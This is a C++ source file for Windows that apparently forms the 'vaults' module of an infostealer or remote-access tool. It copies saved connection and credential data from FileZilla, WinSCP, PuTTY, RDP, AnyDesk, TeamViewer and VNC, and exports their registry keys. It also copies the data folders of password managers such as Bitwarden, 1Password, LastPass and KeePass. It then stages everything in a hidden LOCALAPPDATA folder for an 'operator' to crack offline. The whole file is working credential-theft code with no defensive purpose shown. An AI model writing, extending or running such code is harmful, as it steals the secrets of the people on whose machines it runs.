#include "vaults.h"

#include <windows.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstring>
#include <cwchar>
#include <cwctype>
#include <sstream>
#include <string>
#include <vector>

namespace {

constexpr uint64_t kMaxFileBytes = 8ull * 1024ull * 1024ull;
constexpr uint64_t kMaxTotalBytes = 128ull * 1024ull * 1024ull;

std::wstring env_w(const wchar_t* name) {
    wchar_t value[2048] = {};
    const DWORD n = GetEnvironmentVariableW(name, value, 2048);
    return n > 0 && n < 2048 ? std::wstring(value, n) : std::wstring();
}

std::wstring join_path(const std::wstring& left, const std::wstring& right) {
    if (left.empty()) return right;
    if (right.empty()) return left;
    if (left.back() == L'\\' || left.back() == L'/') return left + right;
    return left + L"\\" + right;
}

bool exists(const std::wstring& path) {
    return GetFileAttributesW(path.c_str()) != INVALID_FILE_ATTRIBUTES;
}

bool is_directory(const std::wstring& path) {
    const DWORD attrs = GetFileAttributesW(path.c_str());
    return attrs != INVALID_FILE_ATTRIBUTES && (attrs & FILE_ATTRIBUTE_DIRECTORY);
}

bool mkdirs(const std::wstring& path) {
    if (path.empty()) return false;
    std::wstring current;
    for (size_t i = 0; i < path.size(); ++i) {
        const wchar_t ch = path[i];
        current.push_back(ch);
        if (ch == L'\\' || ch == L'/') {
            if (current.size() > 1 && current.back() == L'\\' && current[current.size() - 2] == L':') continue;
            CreateDirectoryW(current.c_str(), nullptr);
        }
    }
    CreateDirectoryW(current.c_str(), nullptr);
    return is_directory(path);
}

std::wstring basename_of(const std::wstring& path) {
    const size_t p = path.find_last_of(L"\\/");
    return p == std::wstring::npos ? path : path.substr(p + 1);
}

std::wstring lower_ext(const std::wstring& path) {
    const size_t p = path.find_last_of(L'.');
    if (p == std::wstring::npos) return {};
    std::wstring ext = path.substr(p);
    for (wchar_t& ch : ext) ch = static_cast<wchar_t>(std::towlower(ch));
    return ext;
}

bool suffix_in(const std::wstring& ext, const std::wstring* list, size_t n) {
    for (size_t i = 0; i < n; ++i) {
        if (ext == list[i]) return true;
    }
    return false;
}

std::string narrow(const std::wstring& text) {
    std::string out;
    out.reserve(text.size());
    for (wchar_t ch : text) out.push_back(static_cast<char>(ch));
    return out;
}

std::string json_escape(const std::string& value) {
    std::string out;
    out.reserve(value.size() + 16);
    for (unsigned char ch : value) {
        switch (ch) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (ch < 0x20) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04x", ch);
                    out += buf;
                } else {
                    out.push_back(static_cast<char>(ch));
                }
        }
    }
    return out;
}

class Collector {
public:
    explicit Collector(const std::wstring& out_dir) : root_(join_path(out_dir, L"vaults")) {
        mkdirs(root_);
    }

    VaultsStats finish() {
        write_index();
        return stats_;
    }

    void copy_file(const std::wstring& source, const std::wstring& group, const std::wstring& name) {
        if (!exists(source) || is_directory(source) || stats_.bytes >= kMaxTotalBytes) return;
        const uint64_t size = file_size(source);
        if (size == 0 || size > kMaxFileBytes) return;
        if (stats_.bytes + size > kMaxTotalBytes) return;
        const std::wstring dest = destination(group, name.empty() ? basename_of(source) : name);
        if (dest.empty()) return;
        if (!CopyFileW(source.c_str(), dest.c_str(), FALSE)) return;
        stats_.files += 1;
        stats_.bytes += size;
        index_ << narrow(source) << "\t" << narrow(dest) << "\t" << size << "\r\n";
    }

    void copy_dir(const std::wstring& source, const std::wstring& group, int depth) {
        if (!is_directory(source) || stats_.bytes >= kMaxTotalBytes) return;
        WIN32_FIND_DATAW data = {};
        HANDLE find = FindFirstFileW(join_path(source, L"*").c_str(), &data);
        if (find == INVALID_HANDLE_VALUE) return;
        do {
            if (wcscmp(data.cFileName, L".") == 0 || wcscmp(data.cFileName, L"..") == 0) continue;
            if (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
            const std::wstring child = join_path(source, data.cFileName);
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                if (depth > 0 && !skip_dir(data.cFileName)) {
                    copy_dir(child, group + L"\\" + data.cFileName, depth - 1);
                }
            } else {
                copy_file(child, group, std::wstring());
            }
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }

    void scan(const std::wstring& source, const std::wstring& group, int depth,
              const std::wstring* exts, size_t ext_count) {
        if (!is_directory(source) || stats_.bytes >= kMaxTotalBytes) return;
        WIN32_FIND_DATAW data = {};
        HANDLE find = FindFirstFileW(join_path(source, L"*").c_str(), &data);
        if (find == INVALID_HANDLE_VALUE) return;
        do {
            if (wcscmp(data.cFileName, L".") == 0 || wcscmp(data.cFileName, L"..") == 0) continue;
            if (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
            const std::wstring child = join_path(source, data.cFileName);
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                if (depth > 0 && !skip_dir(data.cFileName)) scan(child, group, depth - 1, exts, ext_count);
            } else {
                const std::wstring ext = lower_ext(data.cFileName);
                if (suffix_in(ext, exts, ext_count)) copy_file(child, group, std::wstring());
            }
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }

    void registry_tree(HKEY root, const wchar_t* subkey, const std::wstring& group, const std::wstring& name) {
        const std::wstring dest = destination(group, name);
        if (dest.empty()) return;
        std::string text;
        export_key(root, subkey, 0, text);
        if (text.empty()) return;
        write_text(dest, text);
        stats_.files += 1;
        stats_.bytes += text.size();
        index_ << narrow(std::wstring(L"REG:") + subkey) << "\t" << narrow(dest)
               << "\t" << text.size() << "\r\n";
    }

private:
    std::wstring root_;
    VaultsStats stats_;
    std::ostringstream index_;

    static bool skip_dir(const std::wstring& name) {
        const wchar_t* skip[] = {
            L"Cache", L"GPUCache", L"Code Cache", L"logs", L"Logs", L"Crashpad",
            L"SingletonLock", L"node_modules", L".git", L"Temp", L"temp",
            L"Service Worker", L"Script Cache", L"GrShaderCache", L"ShaderCache"
        };
        for (const wchar_t* item : skip) {
            if (_wcsicmp(name.c_str(), item) == 0) return true;
        }
        return false;
    }

    static uint64_t file_size(const std::wstring& path) {
        WIN32_FILE_ATTRIBUTE_DATA data = {};
        if (!GetFileAttributesExW(path.c_str(), GetFileExInfoStandard, &data)) return 0;
        return (static_cast<uint64_t>(data.nFileSizeHigh) << 32) | data.nFileSizeLow;
    }

    std::wstring destination(const std::wstring& group, const std::wstring& name) {
        if (stats_.files > 20000) return {};
        std::wstring dir = root_;
        for (const std::wstring& part : split(group)) {
            dir = join_path(dir, part);
            mkdirs(dir);
        }
        std::wstring file = name.empty() ? L"artifact" : name;
        for (wchar_t& ch : file) {
            if (ch == L'\\' || ch == L'/' || ch == L':' || ch == L'*' || ch == L'?' ||
                ch == L'"' || ch == L'<' || ch == L'>' || ch == L'|') {
                ch = L'_';
            }
        }
        return join_path(dir, file);
    }

    static std::vector<std::wstring> split(const std::wstring& value) {
        std::vector<std::wstring> parts;
        size_t start = 0;
        while (start <= value.size()) {
            const size_t p = value.find(L'\\', start);
            const std::wstring part = value.substr(start, p == std::wstring::npos ? std::wstring::npos : p - start);
            if (!part.empty()) parts.push_back(part);
            if (p == std::wstring::npos) break;
            start = p + 1;
        }
        return parts;
    }

    void write_text(const std::wstring& dest, const std::string& data) {
        HANDLE file = CreateFileW(dest.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                                  FILE_ATTRIBUTE_NORMAL, nullptr);
        if (file == INVALID_HANDLE_VALUE) return;
        DWORD written = 0;
        WriteFile(file, data.data(), static_cast<DWORD>(data.size()), &written, nullptr);
        CloseHandle(file);
    }

    void write_index() {
        const std::wstring dest = join_path(root_, L"index.tsv");
        mkdirs(root_);
        write_text(dest, index_.str());
    }

    static std::string value_to_text(DWORD type, const BYTE* data, DWORD size) {
        std::ostringstream out;
        if (type == REG_SZ || type == REG_EXPAND_SZ) {
            const wchar_t* text = reinterpret_cast<const wchar_t*>(data);
            const size_t chars = size / sizeof(wchar_t);
            std::wstring value(text, chars);
            while (!value.empty() && value.back() == L'\0') value.pop_back();
            out << std::string(value.begin(), value.end());
        } else if (type == REG_DWORD && size >= 4) {
            DWORD value = 0;
            memcpy(&value, data, 4);
            out << "0x" << std::hex << value;
        } else if (type == REG_QWORD && size >= 8) {
            unsigned long long value = 0;
            memcpy(&value, data, 8);
            out << "0x" << std::hex << value;
        } else {
            out << "hex:";
            static const char* digits = "0123456789abcdef";
            for (DWORD i = 0; i < size; ++i) {
                if (i) out << ' ';
                out << digits[data[i] >> 4] << digits[data[i] & 0xf];
            }
        }
        return out.str();
    }

    static void export_key(HKEY root, const std::wstring& subkey, int depth, std::string& out) {
        if (depth > 12 || out.size() > 4 * 1024 * 1024) return;
        HKEY key = nullptr;
        if (RegOpenKeyExW(root, subkey.c_str(), 0, KEY_READ, &key) != ERROR_SUCCESS) return;
        out += "[" + narrow(subkey) + "]\r\n";
        DWORD index = 0;
        for (;;) {
            wchar_t name[512] = {};
            DWORD name_len = 512;
            DWORD type = 0;
            DWORD size = 0;
            const LONG r = RegEnumValueW(key, index++, name, &name_len, nullptr, &type, nullptr, &size);
            if (r == ERROR_NO_MORE_ITEMS) break;
            if (r != ERROR_SUCCESS) continue;
            std::vector<BYTE> data(size + 2, 0);
            DWORD data_size = size + 2;
            if (RegQueryValueExW(key, name, nullptr, &type, data.data(), &data_size) != ERROR_SUCCESS) continue;
            out += "\"" + narrow(name) + "\"=\"" + value_to_text(type, data.data(), data_size) + "\"\r\n";
        }
        DWORD subkeys = 0;
        RegQueryInfoKeyW(key, nullptr, nullptr, nullptr, &subkeys, nullptr, nullptr,
                         nullptr, nullptr, nullptr, nullptr, nullptr);
        for (DWORD i = 0; i < subkeys; ++i) {
            wchar_t child[512] = {};
            DWORD child_len = 512;
            if (RegEnumKeyExW(key, i, child, &child_len, nullptr, nullptr, nullptr, nullptr) == ERROR_SUCCESS) {
                export_key(root, subkey + L"\\" + child, depth + 1, out);
            }
        }
        RegCloseKey(key);
    }
};

}  // namespace

std::string op_vaults() {
    const std::wstring local = env_w(L"LOCALAPPDATA");
    const std::wstring base = local.empty() ? env_w(L"TEMP") : join_path(local, L"2Players\\vaults");
    if (base.empty()) return "{\"ok\":false,\"error\":\"sem LOCALAPPDATA\"}";
    const std::wstring run = join_path(base, std::to_wstring(GetTickCount64()));
    const VaultsStats stats = collect_vault_artifacts(run);
    std::ostringstream out;
    out << "{\"ok\":true,\"path\":\"" << json_escape(narrow(run))
        << "\",\"files\":" << stats.files << ",\"bytes\":" << stats.bytes << "}";
    return out.str();
}

VaultsStats collect_vault_artifacts(const std::wstring& out_dir) {
    Collector c(out_dir);
    const std::wstring appdata = env_w(L"APPDATA");
    const std::wstring local = env_w(L"LOCALAPPDATA");
    const std::wstring profile = env_w(L"USERPROFILE");
    const std::wstring programdata = env_w(L"PROGRAMDATA");

    // FileZilla / WinSCP / PuTTY / mRemoteNG / RDP / VNC / remote access.
    c.copy_file(join_path(appdata, L"FileZilla\\recentservers.xml"), L"filezilla", L"");
    c.copy_file(join_path(appdata, L"FileZilla\\sitemanager.xml"), L"filezilla", L"");
    c.copy_file(join_path(appdata, L"FileZilla\\filezilla.xml"), L"filezilla", L"");
    c.copy_file(join_path(appdata, L"WinSCP.ini"), L"winscp", L"");
    c.copy_file(join_path(local, L"WinSCP.ini"), L"winscp", L"");
    c.copy_dir(join_path(appdata, L"PuTTY"), L"putty", 2);
    c.copy_file(join_path(appdata, L"mRemoteNG\\confCons.xml"), L"mremoteng", L"");
    c.copy_file(join_path(appdata, L"mRemoteNG\\confCons.xml.bak"), L"mremoteng", L"");
    c.copy_file(join_path(appdata, L"Microsoft\\Remote Desktop Connection Manager\\RDCMan.settings"), L"rdp", L"");
    c.copy_file(join_path(profile, L"Documents\\RDCMan.settings"), L"rdp", L"");
    c.registry_tree(HKEY_CURRENT_USER, L"Software\\SimonTatham\\PuTTY\\Sessions", L"putty", L"registry.txt");
    c.registry_tree(HKEY_CURRENT_USER, L"Software\\Microsoft\\Terminal Server Client", L"rdp", L"registry.txt");
    const std::wstring rdp_ext[] = {L".rdp", L".rdg"};
    c.scan(join_path(profile, L"Documents"), L"rdp", 3, rdp_ext, 2);
    c.scan(join_path(profile, L"Desktop"), L"rdp", 2, rdp_ext, 2);

    c.copy_dir(join_path(appdata, L"AnyDesk"), L"anydesk\\roaming", 2);
    c.copy_dir(join_path(programdata, L"AnyDesk"), L"anydesk\\programdata", 2);
    c.registry_tree(HKEY_CURRENT_USER, L"Software\\AnyDesk", L"anydesk", L"registry.txt");
    c.copy_dir(join_path(appdata, L"TeamViewer"), L"teamviewer\\roaming", 2);
    c.copy_dir(join_path(programdata, L"TeamViewer"), L"teamviewer\\programdata", 2);
    c.registry_tree(HKEY_CURRENT_USER, L"Software\\TeamViewer", L"teamviewer", L"registry.txt");
    c.registry_tree(HKEY_LOCAL_MACHINE, L"SOFTWARE\\WOW6432Node\\TeamViewer", L"teamviewer", L"registry-hklm.txt");
    c.copy_dir(join_path(appdata, L"RealVNC"), L"vnc\\realvnc", 2);
    c.copy_dir(join_path(programdata, L"RealVNC"), L"vnc\\realvnc-programdata", 2);
    c.copy_dir(join_path(appdata, L"TightVNC"), L"vnc\\tightvnc", 2);
    c.copy_dir(join_path(appdata, L"UltraVNC"), L"vnc\\ultravnc", 2);
    c.registry_tree(HKEY_CURRENT_USER, L"Software\\RealVNC", L"vnc", L"registry-realvnc.txt");
    c.registry_tree(HKEY_CURRENT_USER, L"Software\\TightVNC", L"vnc", L"registry-tightvnc.txt");
    c.registry_tree(HKEY_CURRENT_USER, L"Software\\UltraVNC", L"vnc", L"registry-ultravnc.txt");

    // Password managers: cofr em si (muitos sao criptografados; o operador
    // trabalha offline com o arquivo).
    c.copy_dir(join_path(appdata, L"Bitwarden"), L"bitwarden\\roaming", 3);
    c.copy_dir(join_path(local, L"Bitwarden"), L"bitwarden\\local", 3);
    c.copy_dir(join_path(appdata, L"1Password"), L"1password\\roaming", 3);
    c.copy_dir(join_path(local, L"1Password"), L"1password\\local", 3);
    c.copy_dir(join_path(appdata, L"LastPass"), L"lastpass\\roaming", 3);
    c.copy_dir(join_path(local, L"LastPass"), L"lastpass\\local", 3);
    c.copy_dir(join_path(appdata, L"NordPass"), L"nordpass\\roaming", 3);
    c.copy_dir(join_path(local, L"NordPass"), L"nordpass\\local", 3);
    c.copy_dir(join_path(appdata, L"Dashlane"), L"dashlane\\roaming", 3);
    c.copy_dir(join_path(local, L"Dashlane"), L"dashlane\\local", 3);
    c.copy_dir(join_path(appdata, L"KeePass"), L"keepass\\roaming", 3);
    c.copy_dir(join_path(local, L"KeePass"), L"keepass\\local", 3);
    c.copy_dir(join_path(appdata, L"KeePassXC"), L"keepassxc\\roaming", 3);
    c.copy_dir(join_path(local, L"KeePassXC"), L"keepassxc\\local", 3);
    c.copy_dir(join_path(appdata, L"RoboForm"), L"roboform\\roaming", 3);
    c.copy_dir(join_path(local, L"RoboForm"), L"roboform\\local", 3);

    const std::wstring keepass_ext[] = {L".kdbx", L".kdb", L".psafe3", L".opvault"};
    c.scan(join_path(profile, L"Documents"), L"keepass", 3, keepass_ext, 4);
    c.scan(join_path(profile, L"Desktop"), L"keepass", 2, keepass_ext, 4);
    return c.finish();
}
